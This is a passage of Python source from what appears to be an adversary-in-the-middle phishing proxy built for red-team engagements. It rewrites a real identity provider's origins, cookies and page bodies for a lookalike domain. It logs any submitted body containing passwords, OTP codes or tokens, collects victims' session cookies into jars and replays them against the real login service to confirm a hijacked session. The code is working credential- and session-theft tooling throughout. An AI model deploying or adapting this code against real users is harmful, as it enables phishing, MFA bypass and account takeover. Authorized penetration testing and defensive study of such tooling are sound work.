                pub_netloc = urllib.parse.urlsplit(c.pub_origin).netloc
                return urllib.parse.urlunsplit((parsed.scheme or self.pub_scheme,
                                                pub_netloc, parsed.path, parsed.query, parsed.fragment))
        return url

    def _rewrite_cookie(self, cookie: str, ctx: _UpCtx | None = None) -> str:
        ctx = ctx or self._default_ctx
        parts = [p.strip() for p in cookie.split(";") if p.strip()]
        if not parts:
            return cookie
        name = parts[0].split("=", 1)[0].strip()
        is_host_prefixed = name.startswith("__Host-")
        is_secure_prefixed = is_host_prefixed or name.startswith("__Secure-")
        out = [parts[0]]
        has_path = False
        for p in parts[1:]:
            low = p.lower()
            if low.startswith("path="):
                has_path = True
            if low.startswith("domain="):
                if is_host_prefixed:
                    continue  # __Host- forbids the Domain attribute
                out.append(f"Domain={ctx.pub_host}")
            elif low == "secure":
                if is_secure_prefixed or ctx.pub_origin.startswith("https"):
                    out.append(p)
                # otherwise drop Secure on a plain-HTTP lab proxy (non-prefixed only)
            elif low.startswith("samesite=none") and not ctx.pub_origin.startswith("https") \
                    and not is_secure_prefixed:
                out.append("SameSite=Lax")
            else:
                out.append(p)
        if is_host_prefixed and not has_path:
            out.append("Path=/")
        return "; ".join(out)

    def _rewrite_body(self, body: bytes, headers: list[tuple[str, str]],
                      ctx: _UpCtx | None = None) -> bytes:
        ctx = ctx or self._default_ctx
        ctype = next((v for k, v in headers if k.lower() == "content-type"), "").lower()
        encoding = next((v for k, v in headers if k.lower() == "content-encoding"), "").lower()
        decoded = False
        if encoding and encoding != "identity":
            if "gzip" in encoding:
                try:
                    import gzip as _gzip

                    body = _gzip.decompress(body)
                    decoded = True
                except Exception:
                    return body  # cannot decode in place; leave untouched
            else:
                return body  # never rewrite bytes we cannot decode in place
        if not body or not any(t in ctype for t in ("text/html", "javascript", "json", "text/css")):
            return body
        # surrogateescape round-trips arbitrary bytes losslessly (unlike
        # errors="replace", which mangles non-UTF-8 payloads with U+FFFD).
        text = body.decode("utf-8", errors="surrogateescape")
        candidates: dict[str, str] = {}
        for c in self._all_ctxs():
            up = urllib.parse.urlsplit(c.up_origin)
            candidates.update({
                c.up_origin: c.pub_origin,
                f"//{up.netloc}": f"//{urllib.parse.urlsplit(c.pub_origin).netloc}",
                # JSON-escaped forms: https:\/\/host
                c.up_origin.replace("/", "\\/"): c.pub_origin.replace("/", "\\/"),
                f"//{up.netloc}".replace("/", "\\/"):
                    f"//{urllib.parse.urlsplit(c.pub_origin).netloc}".replace("/", "\\/"),
            })
        # Longest keys first so a mapped origin wins over a bare //host prefix.
        for a, b in sorted(candidates.items(), key=lambda kv: -len(kv[0])):
            if a and a != b:
                text = text.replace(a, b)
        if self.cfg.phishlet is not None:
            variables = {
                "pub_origin": ctx.pub_origin, "pub_host": ctx.pub_host,
                "up_origin": ctx.up_origin, "up_host": ctx.up_host,
                "pub_origin_escaped": ctx.pub_origin.replace("/", "\\/"),
            }
            text = self.cfg.phishlet.apply_text(text, ctx.up_host, variables)
        if decoded:
            self._body_was_decoded = True
        return text.encode("utf-8", errors="surrogateescape")

    # ------------------------------------------------------------------ capture
    def _capture_body(self, jar_key: str, method: str, path: str, headers: dict[str, str], body: bytes) -> None:
        text = body.decode("utf-8", errors="replace")[:8000]
        kind = "form"
        if "json" in headers.get("content-type", ""):
            kind = "json"
        interesting = any(k in text.lower() for k in
                          ("password", "passwd", "otp", "code", "token", "username", "login"))
        if not interesting:
            return
        with self.lock:
            self.store.event("INFO", "aitm", f"{kind} body captured",
                             {"path": path, "jar": jar_key, "body": text[:2000]})
        if self._campaign_id():
            is_token = bool(__import__("re").fullmatch(r"[a-z0-9]{8,}", jar_key or ""))
            self.store.add_capture(self._campaign_id(), f"aitm_{kind}",
                                   {"path": path, "body": text, "jar": jar_key},
                                   token_=jar_key if is_token else None,
                                   ip=jar_key, ua=headers.get("user-agent", ""))
        log().info("aitm", f"captured {kind} body on {path}", ip=jar_key)

    def _capture_cookies(self, jar_key: str, cookie_header: str, path: str) -> None:
        if not cookie_header:
            return
        with self.lock:
            jar = self.jars.setdefault(jar_key, {})
            for part in cookie_header.split(";"):
                if "=" in part:
                    k, v = part.split("=", 1)
                    k, v = k.strip(), v.strip()
                    if k == "vid":
                        continue  # our own binding cookie, never part of the IdP jar
                    if v:
                        jar[k] = v
                    else:
                        jar.pop(k, None)
            self._touch_jar(jar_key)

    def _capture_set_cookies(self, jar_key: str, headers: list[tuple[str, str]], path: str) -> None:
        snapshot: dict[str, str] | None = None
        with self.lock:
            jar = self.jars.setdefault(jar_key, {})
            changed = False
            for k, v in headers:
                if k.lower() != "set-cookie":
                    continue
                first = v.split(";", 1)[0]
                if "=" not in first:
                    continue
                name, value = first.split("=", 1)
                name, value = name.strip(), value.strip()
                if not value:
                    if name in jar:
                        del jar[name]
                        changed = True
                    continue
                if jar.get(name) != value:
                    jar[name] = value
                    changed = True
            if changed:
                # Persist even an emptied jar: a tombstone prevents replay
                # rebuilds from resurrecting pre-deletion cookies.
                snapshot = dict(jar)
                self._touch_jar(jar_key)
        if snapshot is not None:
            log().info("aitm", "session cookies updated", ip=jar_key,
                       names=list(snapshot)[:8], path=path)
            if self._campaign_id():
                is_token = bool(__import__("re").fullmatch(r"[a-z0-9]{8,}", jar_key or ""))
                self.store.add_capture(self._campaign_id(), "aitm_cookies",
                                       {"path": path, "cookies": snapshot, "jar": jar_key,
                                        "jar_cleared": not snapshot},
                                       token_=jar_key if is_token else "",
                                       ip=jar_key)

    def _campaign_id(self) -> int | None:
        if not self.cfg.campaign:
            return None
        camp = self.store.campaign(self.cfg.campaign, self.engagement_id or None)
        return int(camp["id"]) if camp else None

    # ------------------------------------------------------------------ replay
    def replay(self, ip: str, url: str | None = None, timeout: float = 20.0) -> dict[str, Any]:
        """Use a captured cookie jar (keyed by victim token or source IP) against
        the real IdP to confirm session validity.

        This is the impact evidence for the report: an authenticated request made
        with the stolen session, from an authorized test host, scoped to the RoE.
        """
        import requests

        with self.lock:
            jar = dict(self.jars.get(ip) or {})
        if not jar:
            return {"ok": False, "reason": "no cookie jar for that key (token or source IP)"}
        target = url or self.cfg.upstream
        allowed_hosts = {self.up_host} | {c.up_host for c in self._host_ctxs.values()}
        target_host = (urllib.parse.urlsplit(target).hostname or "").lower()
        if target_host not in allowed_hosts:
            return {"ok": False,
                    "reason": f"replay target host {target_host!r} is not a configured upstream; refusing to send session cookies"}
        from ..util import proxies_dict

        r = requests.get(target, cookies=jar, timeout=timeout, allow_redirects=True,
                         proxies=proxies_dict(self.cfg.egress_proxy or ""),
                         headers={"User-Agent": "Mozilla/5.0"})
        # Judge by final path AND body markers: SPA login shells served at "/"
        # must not false-positive as authenticated sessions.
        final_path = urllib.parse.urlsplit(str(r.url)).path.lower()
        unauthenticated = any(x in final_path for x in
                              ("/login", "/signin", "/sign-in", "/auth", "/sso", "/oauth"))
        login_marker = b'type="password"' in (r.content or b"")[:200000].lower()
        authed = r.status_code == 200 and not unauthenticated and not login_marker
        return {"ok": authed, "status": r.status_code, "final_url": str(r.url),
                "final_path": final_path, "login_page_marker": login_marker,
                "cookie_names": list(jar), "bytes": len(r.content)}

    def replay_report(self, ip: str) -> dict[str, Any]:
        res = self.replay(ip)
        if self._campaign_id():
            self.store.add_capture(self._campaign_id(), "session_replay", res, ip=ip)
        return res
